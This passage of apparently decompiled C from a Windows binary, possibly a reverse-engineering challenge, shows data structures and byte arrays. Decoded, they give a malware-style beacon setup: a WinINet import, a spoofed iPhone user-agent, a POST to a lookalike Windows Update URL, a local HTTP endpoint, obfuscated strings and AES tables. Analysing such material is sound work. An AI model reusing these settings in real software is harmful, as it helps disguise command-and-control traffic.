  unsigned __int8 byte_45abb8[4];
  int dword_45abbc;
  unsigned __int8 byte_45abc0[243];
  unsigned __int8 unnamed_45acb3[1];
  unsigned __int8 byte_45acb4[4];
  void *off_45acb8[43];
  unsigned __int8 more_45ad64[8];
  void *more_45ad6c[44];
  int dword_45ae1c;
  unsigned __int8 byte_45ae20[36]; // its end is not proven
  void *more_45ae44[1];
  unsigned __int8 more_45ae48[12];
  void *more_45ae54[1];
  unsigned __int8 more_45ae58[12];
  void *more_45ae64[1];
  unsigned __int8 more_45ae68[12];
  void *more_45ae74[1];
  unsigned __int8 more_45ae78[12];
  void *more_45ae84[1];
  unsigned __int8 more_45ae88[28];
  void *more_45aea4[1];
  unsigned __int8 more_45aea8[8];
  void *more_45aeb0[4];
  unsigned __int8 more_45aec0[24];
  void *more_45aed8[2];
  int dword_45aee0;
  int dword_45aee4[10];
  unsigned __int8 unnamed_45af0c[4];
  void *more_45af10[1];
  unsigned __int8 byte_45af14[4];
  int dword_45af18;
  int dword_45af1c;
  int dword_45af20;
  int dword_45af24;
  int dword_45af28;
  int dword_45af2c;
  int dword_45af30;
  int dword_45af34;
  int dword_45af38;
  int dword_45af3c;
  unsigned __int8 unnamed_45af40[8];
  int dword_45af48;
  int dword_45af4c;
  int dword_45af50;
  int dword_45af54;
  int dword_45af58;
  int dword_45af5c;
  int dword_45af60;
  int dword_45af64;
  unsigned __int8 byte_45af68[4];
  void *more_45af6c[2];
  unsigned __int8 more_45af74[16];
  int dword_45af84;
  int dword_45af88;
  int dword_45af8c;
  int dword_45af90;
};
extern struct data_45a1b8 data_45a1b8;
#define byte_45a1b8 data_45a1b8.byte_45a1b8
#define dword_45a210 data_45a1b8.dword_45a210
#define dword_45a214 data_45a1b8.dword_45a214
#define dword_45a220 data_45a1b8.dword_45a220
#define byte_45a388 data_45a1b8.byte_45a388
#define byte_45a38c data_45a1b8.byte_45a38c
#define dword_45a398 data_45a1b8.dword_45a398
#define dword_45a39c data_45a1b8.dword_45a39c
#define byte_45a3a0 data_45a1b8.byte_45a3a0
#define dword_45a3e0 data_45a1b8.dword_45a3e0
#define dword_45a3f0 data_45a1b8.dword_45a3f0
#define off_45a510 data_45a1b8.off_45a510
#define byte_45a790 data_45a1b8.byte_45a790
#define byte_45a898 data_45a1b8.byte_45a898
#define byte_45a998 data_45a1b8.byte_45a998
#define byte_45abb8 data_45a1b8.byte_45abb8
#define dword_45abbc data_45a1b8.dword_45abbc
#define byte_45abc0 data_45a1b8.byte_45abc0
#define byte_45acb4 data_45a1b8.byte_45acb4
#define off_45acb8 data_45a1b8.off_45acb8
#define dword_45ae1c data_45a1b8.dword_45ae1c
#define byte_45ae20 data_45a1b8.byte_45ae20
#define dword_45aee0 data_45a1b8.dword_45aee0
#define dword_45aee4 data_45a1b8.dword_45aee4
#define byte_45af14 data_45a1b8.byte_45af14
#define dword_45af18 data_45a1b8.dword_45af18
#define dword_45af1c data_45a1b8.dword_45af1c
#define dword_45af20 data_45a1b8.dword_45af20
#define dword_45af24 data_45a1b8.dword_45af24
#define dword_45af28 data_45a1b8.dword_45af28
#define dword_45af2c data_45a1b8.dword_45af2c
#define dword_45af30 data_45a1b8.dword_45af30
#define dword_45af34 data_45a1b8.dword_45af34
#define dword_45af38 data_45a1b8.dword_45af38
#define dword_45af3c data_45a1b8.dword_45af3c
#define dword_45af48 data_45a1b8.dword_45af48
#define dword_45af4c data_45a1b8.dword_45af4c
#define dword_45af50 data_45a1b8.dword_45af50
#define dword_45af54 data_45a1b8.dword_45af54
#define dword_45af58 data_45a1b8.dword_45af58
#define dword_45af5c data_45a1b8.dword_45af5c
#define dword_45af60 data_45a1b8.dword_45af60
#define dword_45af64 data_45a1b8.dword_45af64
#define byte_45af68 data_45a1b8.byte_45af68
#define dword_45af84 data_45a1b8.dword_45af84
#define dword_45af88 data_45a1b8.dword_45af88
#define dword_45af8c data_45a1b8.dword_45af8c
#define dword_45af90 data_45a1b8.dword_45af90
#define unk_45a224 (*(int (*)[89])((char *)&data_45a1b8 + 108))
#define unk_45abc4 (*(_BYTE *)((char *)&data_45a1b8 + 2572))
#define unk_45abd0 (*(unsigned __int8 (*)[592])((char *)&data_45a1b8 + 2584))
#define unk_45aee8 (*(int *)((char *)&data_45a1b8 + 3376))
#define unk_45aeec (*(int *)((char *)&data_45a1b8 + 3380))
#define unk_45aef0 (*(int *)((char *)&data_45a1b8 + 3384))
#define unk_45aef4 (*(int *)((char *)&data_45a1b8 + 3388))
#define unk_45aef8 (*(int *)((char *)&data_45a1b8 + 3392))
#define unk_45aefc (*(int *)((char *)&data_45a1b8 + 3396))
#define unk_45af00 (*(int *)((char *)&data_45a1b8 + 3400))
#define unk_45af04 (*(int *)((char *)&data_45a1b8 + 3404))
#define unk_45af08 (*(int *)((char *)&data_45a1b8 + 3408))
struct data_45b730 { // next to each other, as in the program
  void *off_45b730[1];
  unsigned __int8 more_45b734[24];
  void *off_45b74c[1]; // its end is not proven
  unsigned __int8 more_45b750[24];
  void *more_45b768[1];
  unsigned __int8 more_45b76c[24];
  void *more_45b784[1];
  unsigned __int8 more_45b788[28];
  void *more_45b7a4[1];
  unsigned __int8 more_45b7a8[32];
  void *more_45b7c8[1];
  unsigned __int8 more_45b7cc[20];
};
extern struct data_45b730 data_45b730;
#define off_45b730 data_45b730.off_45b730
#define off_45b74c data_45b730.off_45b74c
struct data_45bcf0 { // next to each other, as in the program
  int dword_45bcf0[1];
  int dword_45bcf4[14];
  unsigned __int8 byte_45bd2c[4]; // its end is not proven
  unsigned __int8 byte_45bd30[4];
  unsigned __int8 byte_45bd34[4];
  unsigned __int8 byte_45bd38[4];
  unsigned __int8 byte_45bd3c[4]; // its end is not proven
  unsigned __int8 byte_45bd40[4];
  unsigned __int8 byte_45bd44[4];
  unsigned __int8 byte_45bd48[4];
  unsigned __int8 byte_45bd4c[4]; // its end is not proven
  unsigned __int8 byte_45bd50[4];
  unsigned __int8 byte_45bd54[4];
  unsigned __int8 byte_45bd58[4];
  unsigned __int8 byte_45bd5c[4]; // its end is not proven
  unsigned __int8 byte_45bd60[4];
  unsigned __int8 byte_45bd64[4];
  unsigned __int8 byte_45bd68[4];
  unsigned __int8 byte_45bd6c[4]; // its end is not proven
  unsigned __int8 byte_45bd70[4];
  unsigned __int8 byte_45bd74[4];
  unsigned __int8 byte_45bd78[4];
  unsigned __int8 byte_45bd7c[4]; // its end is not proven
  unsigned __int8 byte_45bd80[4];
  unsigned __int8 byte_45bd84[4];
  unsigned __int8 byte_45bd88[196];
  int dword_45be4c;
  int dword_45be50;
  int dword_45be54;
  int dword_45be58;
  unsigned __int8 byte_45be5c[4]; // its end is not proven
  unsigned __int8 byte_45be60[4];
  unsigned __int8 byte_45be64[4];
  int dword_45be68[3];
  int dword_45be74;
  unsigned __int8 unnamed_45be78[4];
  int dword_45be7c;
  int dword_45be80;
  int dword_45be84;
  int dword_45be88;
  unsigned __int8 unnamed_45be8c[4];
  int dword_45be90;
  int dword_45be94;
  unsigned __int8 unnamed_45be98[4];
  int dword_45be9c;
  int dword_45bea0;
  int dword_45bea4;
};
extern struct data_45bcf0 data_45bcf0;
#define dword_45bcf0 data_45bcf0.dword_45bcf0
#define dword_45bcf4 data_45bcf0.dword_45bcf4
#define byte_45bd2c data_45bcf0.byte_45bd2c
#define byte_45bd30 data_45bcf0.byte_45bd30
#define byte_45bd34 data_45bcf0.byte_45bd34
#define byte_45bd38 data_45bcf0.byte_45bd38
#define byte_45bd3c data_45bcf0.byte_45bd3c
#define byte_45bd40 data_45bcf0.byte_45bd40
#define byte_45bd44 data_45bcf0.byte_45bd44
#define byte_45bd48 data_45bcf0.byte_45bd48
#define byte_45bd4c data_45bcf0.byte_45bd4c
#define byte_45bd50 data_45bcf0.byte_45bd50
#define byte_45bd54 data_45bcf0.byte_45bd54
#define byte_45bd58 data_45bcf0.byte_45bd58
#define byte_45bd5c data_45bcf0.byte_45bd5c
#define byte_45bd60 data_45bcf0.byte_45bd60
#define byte_45bd64 data_45bcf0.byte_45bd64
#define byte_45bd68 data_45bcf0.byte_45bd68
#define byte_45bd6c data_45bcf0.byte_45bd6c
#define byte_45bd70 data_45bcf0.byte_45bd70
#define byte_45bd74 data_45bcf0.byte_45bd74
#define byte_45bd78 data_45bcf0.byte_45bd78
#define byte_45bd7c data_45bcf0.byte_45bd7c
#define byte_45bd80 data_45bcf0.byte_45bd80
#define byte_45bd84 data_45bcf0.byte_45bd84
#define byte_45bd88 data_45bcf0.byte_45bd88
#define dword_45be4c data_45bcf0.dword_45be4c
#define dword_45be50 data_45bcf0.dword_45be50
#define dword_45be54 data_45bcf0.dword_45be54
#define dword_45be58 data_45bcf0.dword_45be58
#define byte_45be5c data_45bcf0.byte_45be5c
#define byte_45be60 data_45bcf0.byte_45be60
#define byte_45be64 data_45bcf0.byte_45be64
#define dword_45be68 data_45bcf0.dword_45be68
#define dword_45be74 data_45bcf0.dword_45be74
#define dword_45be7c data_45bcf0.dword_45be7c
#define dword_45be80 data_45bcf0.dword_45be80
#define dword_45be84 data_45bcf0.dword_45be84
#define dword_45be88 data_45bcf0.dword_45be88
#define dword_45be90 data_45bcf0.dword_45be90
#define dword_45be94 data_45bcf0.dword_45be94
#define dword_45be9c data_45bcf0.dword_45be9c
#define dword_45bea0 data_45bcf0.dword_45bea0
#define dword_45bea4 data_45bcf0.dword_45bea4
extern int dword_45bee0;
struct data_45c1b4 { // next to each other, as in the program
  int dword_45c1b4[2];
  int dword_45c1bc;
  int dword_45c1c0;
  unsigned __int8 unnamed_45c1c4[4];
  int dword_45c1c8;
  unsigned __int8 unnamed_45c1cc[4];
  int dword_45c1d0;
};
#define dword_45c1b4 data_45c1b4.dword_45c1b4
#define dword_45c1bc data_45c1b4.dword_45c1bc
#define dword_45c1c0 data_45c1b4.dword_45c1c0
#define dword_45c1c8 data_45c1b4.dword_45c1c8
#define dword_45c1d0 data_45c1b4.dword_45c1d0
struct data_45c1f8 { // next to each other, as in the program
  unsigned __int8 byte_45c1f8[50];
  unsigned __int8 byte_45c22a[520];
  unsigned __int16 word_45c432;
  unsigned __int8 unnamed_45c434[1004];
  int dword_45c820[64]; // its end is not proven
  unsigned __int8 byte_45c920[260];
  unsigned __int8 byte_45ca24;
  unsigned __int8 unnamed_45ca25[3];
  int dword_45ca28;
  unsigned __int8 unnamed_45ca2c[4];
  unsigned __int8 byte_45ca30[336]; // its end is not proven
  int dword_45cb80;
  int dword_45cb84;
  int dword_45cb88;
  unsigned __int16 word_45cb8c[5];
  unsigned __int8 unnamed_45cb96[2];
  int dword_45cb98;
  int dword_45cb9c;
  unsigned __int8 unnamed_45cba0[4];
  int dword_45cba4;
  int dword_45cba8;
  int dword_45cbac;
  int dword_45cbb0;
  int dword_45cbb4;
  int dword_45cbb8;
  int dword_45cbbc;
  unsigned __int8 unnamed_45cbc0[4];
  int dword_45cbc4;
};
#define byte_45c1f8 data_45c1f8.byte_45c1f8
#define byte_45c22a data_45c1f8.byte_45c22a
#define word_45c432 data_45c1f8.word_45c432
#define dword_45c820 data_45c1f8.dword_45c820
#define byte_45c920 data_45c1f8.byte_45c920
#define byte_45ca24 data_45c1f8.byte_45ca24
#define dword_45ca28 data_45c1f8.dword_45ca28
#define byte_45ca30 data_45c1f8.byte_45ca30
#define dword_45cb80 data_45c1f8.dword_45cb80
#define dword_45cb84 data_45c1f8.dword_45cb84
#define dword_45cb88 data_45c1f8.dword_45cb88
#define word_45cb8c data_45c1f8.word_45cb8c
#define dword_45cb98 data_45c1f8.dword_45cb98
#define dword_45cb9c data_45c1f8.dword_45cb9c
#define dword_45cba4 data_45c1f8.dword_45cba4
#define dword_45cba8 data_45c1f8.dword_45cba8
#define dword_45cbac data_45c1f8.dword_45cbac
#define dword_45cbb0 data_45c1f8.dword_45cbb0
#define dword_45cbb4 data_45c1f8.dword_45cbb4
#define dword_45cbb8 data_45c1f8.dword_45cbb8
#define dword_45cbbc data_45c1f8.dword_45cbbc
#define dword_45cbc4 data_45c1f8.dword_45cbc4
struct data_45cbe4 { // next to each other, as in the program
  unsigned __int8 byte_45cbe4[4];
  unsigned __int8 byte_45cbe8[20];
  int dword_45cbfc;
  unsigned __int8 unnamed_45cc00[4];
  volatile int unk_45cc04;
  int dword_45cc08;
  int dword_45cc0c;
  int dword_45cc10;
  int dword_45cc14;
  int dword_45cc18[1];
  int dword_45cc1c;
  unsigned __int8 unnamed_45cc20[160];
  unsigned __int8 byte_45ccc0[4932];
  int dword_45e004;
  unsigned __int8 unnamed_45e008[24];
  int dword_45e020;
  int dword_45e024;
  int dword_45e028;
  int dword_45e02c;
  int dword_45e030;
  int dword_45e034;
  int dword_45e038;
  int dword_45e03c;
  int dword_45e040;
  int dword_45e044;
  int dword_45e048;
  int dword_45e04c;
  int dword_45e050;
  int dword_45e054;
  int dword_45e058;
  int dword_45e05c;
  int dword_45e060;
  int dword_45e064;
  int dword_45e068;
  int dword_45e06c;
  int dword_45e070;
  int dword_45e074;
  int dword_45e078;
  int dword_45e07c;
  int dword_45e080;
  int dword_45e084;
  int dword_45e088;
  int dword_45e08c;
  int dword_45e090;
  int dword_45e094;
  int dword_45e098;
  int dword_45e09c;
  int dword_45e0a0;
};
extern struct data_45cbe4 data_45cbe4;
#define byte_45cbe4 data_45cbe4.byte_45cbe4
#define byte_45cbe8 data_45cbe4.byte_45cbe8
#define dword_45cbfc data_45cbe4.dword_45cbfc
#define unk_45cc04 data_45cbe4.unk_45cc04
#define dword_45cc08 data_45cbe4.dword_45cc08
#define dword_45cc0c data_45cbe4.dword_45cc0c
#define dword_45cc10 data_45cbe4.dword_45cc10
#define dword_45cc14 data_45cbe4.dword_45cc14
#define dword_45cc18 data_45cbe4.dword_45cc18
#define dword_45cc1c data_45cbe4.dword_45cc1c
#define byte_45ccc0 data_45cbe4.byte_45ccc0
#define dword_45e004 data_45cbe4.dword_45e004
#define dword_45e020 data_45cbe4.dword_45e020
#define dword_45e024 data_45cbe4.dword_45e024
#define dword_45e028 data_45cbe4.dword_45e028
#define dword_45e02c data_45cbe4.dword_45e02c
#define dword_45e030 data_45cbe4.dword_45e030
#define dword_45e034 data_45cbe4.dword_45e034
#define dword_45e038 data_45cbe4.dword_45e038
#define dword_45e03c data_45cbe4.dword_45e03c
#define dword_45e040 data_45cbe4.dword_45e040
#define dword_45e044 data_45cbe4.dword_45e044
#define dword_45e048 data_45cbe4.dword_45e048
#define dword_45e04c data_45cbe4.dword_45e04c
#define dword_45e050 data_45cbe4.dword_45e050
#define dword_45e054 data_45cbe4.dword_45e054
#define dword_45e058 data_45cbe4.dword_45e058
#define dword_45e05c data_45cbe4.dword_45e05c
#define dword_45e060 data_45cbe4.dword_45e060
#define dword_45e064 data_45cbe4.dword_45e064
#define dword_45e068 data_45cbe4.dword_45e068
#define dword_45e06c data_45cbe4.dword_45e06c
#define dword_45e070 data_45cbe4.dword_45e070
#define dword_45e074 data_45cbe4.dword_45e074
#define dword_45e078 data_45cbe4.dword_45e078
#define dword_45e07c data_45cbe4.dword_45e07c
#define dword_45e080 data_45cbe4.dword_45e080
#define dword_45e084 data_45cbe4.dword_45e084
#define dword_45e088 data_45cbe4.dword_45e088
#define dword_45e08c data_45cbe4.dword_45e08c
#define dword_45e090 data_45cbe4.dword_45e090
#define dword_45e094 data_45cbe4.dword_45e094
#define dword_45e098 data_45cbe4.dword_45e098
#define dword_45e09c data_45cbe4.dword_45e09c
#define dword_45e0a0 data_45cbe4.dword_45e0a0
struct data_43f2b8 data_43f2b8 = {
  {18, 17, 83, 70, 36, 5, 14, 127, 32, 6, 65, 85, 36, 5, 69, 92, 53, 70, 97, 71, 53, 7, 77, 83, 53, 1, 79, 92, 111, 12, 76, 94, 97, 24, 82, 93, 
  35, 9, 66, 94, 56, 72, 67, 93, 52, 4, 68, 18, 47, 7, 84, 18, 35, 13, 0, 84, 46, 29, 78, 86, 97, 7, 82, 18, 54, 9, 83, 18, 47, 7, 84, 18, 34, 
  7, 77, 66, 32, 28, 73, 80, 45, 13, 14, 18, 12, 9, 89, 80, 36, 72, 89, 93, 52, 72, 78, 87, 36, 12, 0, 70, 41, 1, 83, 13, 97, 28, 73, 92, 56, 
  29, 82, 94, 111, 11, 79, 95, 110, 31, 73, 92, 44, 15, 84, 84, 54, 3, 20, 50, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 69, 114, 114, 111, 114},
  {164, 59, 1, 105, 135, 62, 68, 37, 170, 8, 45, 86, 183, 22, 60, 37, 210, 34, 77, 125, 204, 122, 60, 119, 155, 122, 7, 107, 194, 59, 72, 82, 
  139, 52, 95, 37, 145, 35, 27, 113, 135, 55, 72, 114, 139, 46, 0, 37, 150, 50, 1, 118, 194, 51, 6, 118, 150, 59, 4, 105, 135, 62, 72, 40, 194, 
  46, 1, 107, 155, 47, 26, 105, 204, 57, 7, 104, 205, 45, 1, 107, 143, 61, 28, 99, 149, 49, 92, 5, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 119, 105, 110, 105, 110, 101, 116, 46, 100, 108, 108, 0, 0, 0, 0, 0, 73, 110, 116, 101, 114, 110, 101, 116, 79, 112, 101, 110, 
  65, 0, 0, 0, 0, 0, 0, 0, 77, 0, 111, 0, 122, 0, 105, 0, 108, 0, 108, 0, 97, 0, 47, 0, 53, 0, 46, 0, 48, 0, 32, 0, 40, 0, 105, 0, 80, 0, 104, 
  0, 111, 0, 110, 0, 101, 0, 59, 0, 32, 0, 67, 0, 80, 0, 85, 0, 32, 0, 105, 0, 80, 0, 104, 0, 111, 0, 110, 0, 101, 0, 32, 0, 79, 0, 83, 0, 32, 
  0, 56, 0, 95, 0, 48, 0, 32, 0, 108, 0, 105, 0, 107, 0, 101, 0, 32, 0, 77, 0, 97, 0, 99, 0, 32, 0, 79, 0, 83, 0, 32, 0, 88, 0, 41, 0, 32, 0, 
  65, 0, 112, 0, 112, 0, 108, 0, 101, 0, 87, 0, 101, 0, 98, 0, 75, 0, 105, 0, 116, 0, 47, 0, 54, 0, 48, 0, 48, 0, 46, 0, 49, 0, 46, 0, 51, 0, 
  32, 0, 40, 0, 75, 0, 72, 0, 84, 0, 77, 0, 76, 0, 44, 0, 32, 0, 108, 0, 105, 0, 107, 0, 101, 0, 32, 0, 71, 0, 101, 0, 99, 0, 107, 0, 111, 0, 
  41, 0, 32, 0, 86, 0, 101, 0, 114, 0, 115, 0, 105, 0, 111, 0, 110, 0, 47, 0, 56, 0, 46, 0, 48, 0, 32, 0, 77, 0, 111, 0, 98, 0, 105, 0, 108, 0, 
  101, 0, 47, 0, 49, 0, 50, 0, 65, 0, 52, 0, 51, 0, 52, 0, 53, 0, 100, 0, 32, 0, 83, 0, 97, 0, 102, 0, 97, 0, 114, 0, 105, 0, 47, 0, 54, 0, 48, 
  0, 48, 0, 46, 0, 49, 0, 46, 0, 52, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 80, 0, 79, 0, 83, 0, 84, 0, 0, 0, 0, 0, 0, 0, 0, 0, 104, 0, 116, 0, 116, 0, 
  112, 0, 115, 0, 58, 0, 47, 0, 47, 0, 119, 0, 119, 0, 119, 0, 46, 0, 119, 0, 105, 0, 110, 0, 100, 0, 111, 0, 119, 0, 115, 0, 117, 0, 112, 0, 
  100, 0, 97, 0, 116, 0, 101, 0, 46, 0, 99, 0, 111, 0, 109, 0, 47, 0, 117, 0, 112, 0, 100, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 77, 0, 58, 0, 92, 0, 119, 0, 104, 0, 105, 0, 115, 0, 107, 0, 101, 0, 121, 0, 95, 0, 116, 0, 97, 0, 110, 0, 103, 0, 111, 0, 95, 0, 102, 
  0, 108, 0, 97, 0, 114, 0, 101, 0, 111, 0, 110, 0, 46, 0, 100, 0, 108, 0, 108, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 204, 190, 
  98, 177, 211, 168, 100, 240, 197, 161, 109, 222, 0, 0, 0, 0, 18, 11, 167, 101, 56, 10, 177, 115, 62, 54, 160, 73, 37, 13, 184, 66, 20, 28, 
  213, 0, 0, 0, 0, 0, 191, 164, 95, 81, 231, 163, 65, 82, 248, 169, 113, 0, 0, 0, 0, 0, 108, 160, 241, 144, 18, 119, 98, 71, 134, 181, 122, 94, 
  186, 107, 219, 2, 0, 0, 0, 0, 251, 84, 3, 71, 248, 87, 12, 27, 251, 87, 23, 71, 157, 0, 0, 0, 31, 217, 109, 75, 76, 0, 0, 0, 77, 58, 92, 119, 
  104, 105, 115, 107, 101, 121, 95, 116, 97, 110, 103, 111, 95, 102, 108, 97, 114, 101, 111, 110, 46, 100, 108, 108, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 102, 0, 105, 0, 108, 0, 101, 0, 58, 0, 47, 0, 47, 0, 47, 0, 77, 0, 58, 0, 47, 0, 119, 0, 104, 0, 105, 0, 115, 0, 107, 0, 101, 0, 
  121, 0, 95, 0, 116, 0, 97, 0, 110, 0, 103, 0, 111, 0, 95, 0, 102, 0, 108, 0, 97, 0, 114, 0, 101, 0, 111, 0, 110, 0, 46, 0, 100, 0, 108, 0, 
  108, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 98, 105, 116, 115, 105, 103, 100, 46, 100, 108, 108, 0, 0, 0, 0, 0, 73, 110, 105, 
  116, 105, 97, 108, 105, 122, 101, 69, 120},
  {6, 106, 222, 72, 25, 109, 134, 79, 7, 117, 168},
  {244, 32, 36, 166, 227, 82},
};
__declspec(align(16)) struct data_43f8a0 data_43f8a0 = {
  {180, 82, 78, 55, 189, 86, 83, 105, 184, 74, 86, 71},
  {155, 75, 23, 11, 154, 81, 10, 15, 186, 94, 15, 18, 169, 90, 99},
  {33, 60, 155, 148, 42, 58, 138, 133, 29, 45, 167, 144, 29, 56, 167, 133, 7, 44, 131, 129, 105},
  {236, 65, 113, 155, 229, 81, 97, 190, 214, 89, 5},
  {101, 150, 131, 216, 127, 135, 154, 199, 91, 135, 162, 218, 65, 226},
  {231, 253, 189, 103, 251, 236, 187, 122, 198, 231, 168, 99, 202, 137},
  {50, 230, 247, 110, 40, 247, 224, 123, 19, 228, 230, 86, 14, 230, 243, 76, 31, 227, 246, 123, 9, 230, 131},
  {207, 220, 102, 247, 212, 205, 124, 227, 207, 220, 102, 247, 213, 205, 97, 247, 232, 198, 97, 226, 135, 0, 0, 0, 0, 0, 0, 0, 104, 0, 116, 0, 
  116, 0, 112, 0, 58, 0, 47, 0, 47, 0, 49, 0, 50, 0, 55, 0, 46, 0, 48, 0, 46, 0, 48, 0, 46, 0, 49, 0, 58, 0, 57, 0, 57, 0, 57, 0, 57, 0, 47, 0, 
  115, 0, 111, 0, 109, 0, 101, 0, 47, 0, 116, 0, 104, 0, 105, 0, 110, 0, 103, 0, 46, 0, 97, 0, 115, 0, 112, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 79, 75, 0, 0, 78, 111, 116, 32, 73, 109, 112, 108, 101, 109, 101, 110, 116, 101, 100, 0, 0, 0, 0, 0, 116, 101, 120, 116, 47, 
  104, 116, 109, 108},
  {38, 0, 0, 0, 165, 99, 99, 198, 132, 124, 124, 248, 153, 119, 119, 238, 141, 123, 123, 246, 13, 242, 242, 255, 189, 107, 107, 214, 177, 111, 
  111, 222, 84, 197, 197, 145, 80, 48, 48, 96, 3, 1, 1, 2, 169, 103, 103, 206, 125, 43, 43, 86, 25, 254, 254, 231, 98, 215, 215, 181, 230, 171, 
  171, 77, 154, 118, 118, 236, 69, 202, 202, 143, 157, 130, 130, 31, 64, 201, 201, 137, 135, 125, 125, 250, 21, 250, 250, 239, 235, 89, 89, 
  178, 201, 71, 71, 142, 11, 240, 240, 251, 236, 173, 173, 65, 103, 212, 212, 179, 253, 162, 162, 95, 234, 175, 175, 69, 191, 156, 156, 35, 
  247, 164, 164, 83, 150, 114, 114, 228, 91, 192, 192, 155, 194, 183, 183, 117, 28, 253, 253, 225, 174, 147, 147, 61, 106, 38, 38, 76, 90, 54, 
  54, 108, 65, 63, 63, 126, 2, 247, 247, 245, 79, 204, 204, 131, 92, 52, 52, 104, 244, 165, 165, 81, 52, 229, 229, 209, 8, 241, 241, 249, 147, 
  113, 113, 226, 115, 216, 216, 171, 83, 49, 49, 98, 63, 21, 21, 42, 12, 4, 4, 8, 82, 199, 199, 149, 101, 35, 35, 70, 94, 195, 195, 157, 40, 
  24, 24, 48, 161, 150, 150, 55, 15, 5, 5, 10, 181, 154, 154, 47, 9, 7, 7, 14, 54, 18, 18, 36, 155, 128, 128, 27, 61, 226, 226, 223, 38, 235, 
  235, 205, 105, 39, 39, 78, 205, 178, 178, 127, 159, 117, 117, 234, 27, 9, 9, 18, 158, 131, 131, 29, 116, 44, 44, 88, 46, 26, 26, 52, 45, 27, 
  27, 54, 178, 110, 110, 220, 238, 90, 90, 180, 251, 160, 160, 91, 246, 82, 82, 164, 77, 59, 59, 118, 97, 214, 214, 183, 206, 179, 179, 125, 
  123, 41, 41, 82, 62, 227, 227, 221, 113, 47, 47, 94, 151, 132, 132, 19, 245, 83, 83, 166, 104, 209, 209, 185, 0, 0, 0, 0, 44, 237, 237, 193, 
  96, 32, 32, 64, 31, 252, 252, 227, 200, 177, 177, 121, 237, 91, 91, 182, 190, 106, 106, 212, 70, 203, 203, 141, 217, 190, 190, 103, 75, 57, 
  57, 114, 222, 74, 74, 148, 212, 76, 76, 152, 232, 88, 88, 176, 74, 207, 207, 133, 107, 208, 208, 187, 42, 239, 239, 197, 229, 170, 170, 79, 
  22, 251, 251, 237, 197, 67, 67, 134, 215, 77, 77, 154, 85, 51, 51, 102, 148, 133, 133, 17, 207, 69, 69, 138, 16, 249, 249, 233, 6, 2, 2, 4, 
  129, 127, 127, 254, 240, 80, 80, 160, 68, 60, 60, 120, 186, 159, 159, 37, 227, 168, 168, 75, 243, 81, 81, 162, 254, 163, 163, 93, 192, 64, 
  64, 128, 138, 143, 143, 5, 173, 146, 146, 63, 188, 157, 157, 33, 72, 56, 56, 112, 4, 245, 245, 241, 223, 188, 188, 99, 193, 182, 182, 119, 
  117, 218, 218, 175, 99, 33, 33, 66, 48, 16, 16, 32, 26, 255, 255, 229, 14, 243, 243, 253, 109, 210, 210, 191, 76, 205, 205, 129, 20, 12, 12, 
  24, 53, 19, 19, 38, 47, 236, 236, 195, 225, 95, 95, 190, 162, 151, 151, 53, 204, 68, 68, 136, 57, 23, 23, 46, 87, 196, 196, 147, 242, 167, 
  167, 85, 130, 126, 126, 252, 71, 61, 61, 122, 172, 100, 100, 200, 231, 93, 93, 186, 43, 25, 25, 50, 149, 115, 115, 230, 160, 96, 96, 192, 
  152, 129, 129, 25, 209, 79, 79, 158, 127, 220, 220, 163, 102, 34, 34, 68, 126, 42, 42, 84, 171, 144, 144, 59, 131, 136, 136, 11, 202, 70, 70, 
  140, 41, 238, 238, 199, 211, 184, 184, 107, 60, 20, 20, 40, 121, 222, 222, 167, 226, 94, 94, 188, 29, 11, 11, 22, 118, 219, 219, 173, 59, 
  224, 224, 219, 86, 50, 50, 100, 78, 58, 58, 116, 30, 10, 10, 20, 219, 73, 73, 146, 10, 6, 6, 12, 108, 36, 36, 72, 228, 92, 92, 184, 93, 194, 
  194, 159, 110, 211, 211, 189, 239, 172, 172, 67, 166, 98, 98, 196, 168, 145, 145, 57, 164, 149, 149, 49, 55, 228, 228, 211, 139, 121, 121, 
  242, 50, 231, 231, 213, 67, 200, 200, 139, 89, 55, 55, 110, 183, 109, 109, 218, 140, 141, 141, 1, 100, 213, 213, 177, 210, 78, 78, 156, 224, 
  169, 169, 73, 180, 108, 108, 216, 250, 86, 86, 172, 7, 244, 244, 243, 37, 234, 234, 207, 175, 101, 101, 202, 142, 122, 122, 244, 233, 174, 
  174, 71, 24, 8, 8, 16, 213, 186, 186, 111, 136, 120, 120, 240, 111, 37, 37, 74, 114, 46, 46, 92, 36, 28, 28, 56, 241, 166, 166, 87, 199, 180, 
  180, 115, 81, 198, 198, 151, 35, 232, 232, 203, 124, 221, 221, 161, 156, 116, 116, 232, 33, 31, 31, 62, 221, 75, 75, 150, 220, 189, 189, 97, 
  134, 139, 139, 13, 133, 138, 138, 15, 144, 112, 112, 224, 66, 62, 62, 124, 196, 181, 181, 113, 170, 102, 102, 204, 216, 72, 72, 144, 5, 3, 3, 
  6, 1, 246, 246, 247, 18, 14, 14, 28, 163, 97, 97, 194, 95, 53, 53, 106, 249, 87, 87, 174, 208, 185, 185, 105, 145, 134, 134, 23, 88, 193, 
  193, 153, 39, 29, 29, 58, 185, 158, 158, 39, 56, 225, 225, 217, 19, 248, 248, 235, 179, 152, 152, 43, 51, 17, 17, 34, 187, 105, 105, 210, 
  112, 217, 217, 169, 137, 142, 142, 7, 167, 148, 148, 51, 182, 155, 155, 45, 34, 30, 30, 60, 146, 135, 135, 21, 32, 233, 233, 201, 73, 206, 
  206, 135, 255, 85, 85, 170, 120, 40, 40, 80, 122, 223, 223, 165, 143, 140, 140, 3, 248, 161, 161, 89, 128, 137, 137, 9, 23, 13, 13, 26, 218, 
